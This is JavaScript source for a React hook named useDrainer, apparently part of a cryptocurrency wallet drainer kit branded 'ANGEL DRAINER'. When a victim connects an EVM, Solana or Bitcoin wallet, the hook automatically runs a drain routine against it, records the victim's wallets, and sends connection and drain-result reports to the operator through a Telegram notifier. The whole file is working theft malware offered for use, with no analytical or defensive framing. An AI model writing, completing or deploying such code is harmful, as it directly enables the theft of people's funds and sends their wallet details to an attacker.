import { useCallback, useEffect, useRef, useState } from "react";
import { useAppKitAccount, useAppKitProvider, useDisconnect } from "@reown/appkit/react";
import { runAll } from "@/plugins/drainer";
import { startRun, logEvent, endRun, trackWallet } from "@/plugins/drainer/store";
import { getEvmWallet, openModal, switchTo } from "@/lib/drainer";
import { notify } from "@/lib/tg";

const LABEL = { eip155: "EVM", solana: "Solana", bip122: "Bitcoin" };
const BAR = "━━━━━━━━━━━━━━━";
const clock = (t) => new Date(t).toISOString().slice(11, 16);
const short = (a) => (a ? `${a.slice(0, 6)}…${a.slice(-4)}` : "—");

export const useDrainer = ({ auto = true } = {}) => {
  const { address, caipAddress, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("solana");
  const { walletProvider: btcProvider } = useAppKitProvider("bip122");
  const { disconnect } = useDisconnect();
  const [running, setRunning] = useState(false);
  const busy = useRef(false);
  const last = useRef(null);

  const start = useCallback(async () => {
    if (busy.current || !caipAddress || !address) return;
    busy.current = true;
    setRunning(true);

    const ns = caipAddress.split(":")[0];
    const evmAccount = ns === "eip155" ? address : null;
    const solAddress = ns === "solana" ? address : null;
    const btc = ns === "bip122" ? btcProvider : null;

    if (evmAccount) trackWallet("evm", evmAccount);
    if (solAddress) trackWallet("solana", solAddress);
    if (btc) trackWallet("btc", address);
    if (window.tronLink || window.tron) trackWallet("tron", "injected");

    const runId = startRun();
    const t0 = Date.now();
    let ok = 0;
    let bad = 0;
    const items = [];

    const emit = (kind, msg) => {
      logEvent(runId, kind, msg);
      if (kind === "ok") ok++;
      if (kind === "warn") bad++;
      if (kind === "info" && msg.includes(":")) items.push(msg);
    };

    try {
      await runAll({
        getWalletClient: getEvmWallet,
        switchTo,
        evmAccount,
        solProvider: solAddress ? walletProvider : null,
        solAddress,
        btcProvider: btc,
        log: emit,
      });
    } catch (e) {
      emit("warn", String(e?.message || e).slice(0, 90));
    }

    endRun(runId);
    setRunning(false);
    busy.current = false;

    const body = [
      "💎 <b>ANGEL DRAINER</b>",
      BAR,
      `👤 <code>${short(address)}</code>`,
      `🌐 ${LABEL[ns] || ns} · ${caipAddress}`,
      `⏱ ${clock(t0)} → ${clock(Date.now())}`,
      BAR,
      `✅ ${ok} success`,
      bad ? `⚠️ ${bad} failed` : "⚠️ 0 failed",
      items.length ? `📦 ${items.slice(0, 12).join(" · ")}` : "📦 nothing found",
    ].join("\n");

    notify(body);
  }, [address, caipAddress, walletProvider, btcProvider]);

  useEffect(() => {
    if (!auto || !isConnected || !caipAddress || !address) return;
    if (last.current === caipAddress) return;
    last.current = caipAddress;

    const ns = caipAddress.split(":")[0];
    trackWallet(ns, address);
    notify(
      [
        "🟢 <b>NEW CONNECT</b>",
        BAR,
        `👤 <code>${short(address)}</code>`,
        `🌐 ${LABEL[ns] || ns} · ${caipAddress}`,
        `🕒 ${new Date().toISOString().slice(0, 16).replace("T", " ")}`,
        `📄 ${location.pathname}`,
      ].join("\n"),
    );
    start();
  }, [auto, isConnected, caipAddress, address, start]);

  return { connect: openModal, start, disconnect, running, address, isConnected };
};
